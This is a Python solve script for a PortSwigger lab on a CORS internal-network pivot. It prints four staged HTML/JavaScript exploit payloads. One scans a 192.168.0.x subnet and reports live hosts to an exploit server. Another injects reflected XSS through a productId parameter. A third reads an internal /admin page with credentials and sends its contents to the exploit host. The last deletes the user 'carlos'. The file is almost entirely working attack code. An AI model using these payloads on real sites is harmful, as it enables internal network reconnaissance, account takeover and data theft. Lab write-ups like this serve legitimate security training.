#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: CORS vulnerability with internal network pivot attack.

Prints the multi-stage exploit HTML payloads.
Run each stage, deliver to victim, and observe the exploit server log between stages.

Stage 1: Scan 192.168.0.0/24 to find internal host.
Stage 2: Confirm XSS on internal host's productId parameter.
Stage 3: Use XSS to read /admin and exfiltrate.
Stage 4: Use XSS to delete carlos.
"""

import argparse


STAGE1 = """\
<!-- Stage 1: Scan internal network for the host -->
<script>
var exploit = 'https://{exploit_host}/log';
for (var i = 0; i <= 255; i++) {{
  (function(j) {{
    var img = new Image();
    img.onload  = function() {{ fetch(exploit + '?found=192.168.0.' + j); }};
    img.onerror = function() {{ /* no host */ }};
    img.src = 'http://192.168.0.' + j + ':8080';
  }})(i);
}}
</script>
"""

STAGE2 = """\
<!-- Stage 2: Confirm XSS on internal host at {internal_ip} -->
<script>
  document.location = "http://{internal_ip}:8080/product?productId=1" +
    "<script>document.location='https://{exploit_host}/log?xss=ok'<\\/script>";
</script>
"""

STAGE3 = """\
<!-- Stage 3: Exfiltrate /admin via XSS pivot from {internal_ip} -->
<script>
  var xss = encodeURIComponent(
    '<script>' +
    'var r=new XMLHttpRequest();' +
    'r.onload=function(){' +
    '  new Image().src="https://{exploit_host}/log?admin="+encodeURIComponent(this.responseText);' +
    '};' +
    'r.open("GET","http://{internal_ip}:8080/admin",true);' +
    'r.withCredentials=true;' +
    'r.send();' +
    '<\\/script>'
  );
  document.location = "http://{internal_ip}:8080/product?productId=" + xss;
</script>
"""

STAGE4 = """\
<!-- Stage 4: Delete carlos via XSS pivot (replace TOKEN and PATH from Stage 3 response) -->
<script>
  var xss = encodeURIComponent(
    '<script>' +
    'var r=new XMLHttpRequest();' +
    'r.open("GET","http://{internal_ip}:8080/admin/delete?username=carlos",true);' +
    'r.withCredentials=true;' +
    'r.send();' +
    '<\\/script>'
  );
  document.location = "http://{internal_ip}:8080/product?productId=" + xss;
</script>
"""


def main():
    parser = argparse.ArgumentParser(
        description="CORS internal network pivot attack — multi-stage exploit generator"
    )
    parser.add_argument("exploit_host", help="Exploit server hostname")
    parser.add_argument("--stage", type=int, choices=[1, 2, 3, 4], default=1)
    parser.add_argument("--internal-ip", default="192.168.0.52",
                        help="Internal IP found in Stage 1")
    args = parser.parse_args()

    stages = {
        1: STAGE1.format(exploit_host=args.exploit_host),
        2: STAGE2.format(exploit_host=args.exploit_host, internal_ip=args.internal_ip),
        3: STAGE3.format(exploit_host=args.exploit_host, internal_ip=args.internal_ip),
        4: STAGE4.format(exploit_host=args.exploit_host, internal_ip=args.internal_ip),
    }

    print(stages[args.stage])


if __name__ == "__main__":
    main()
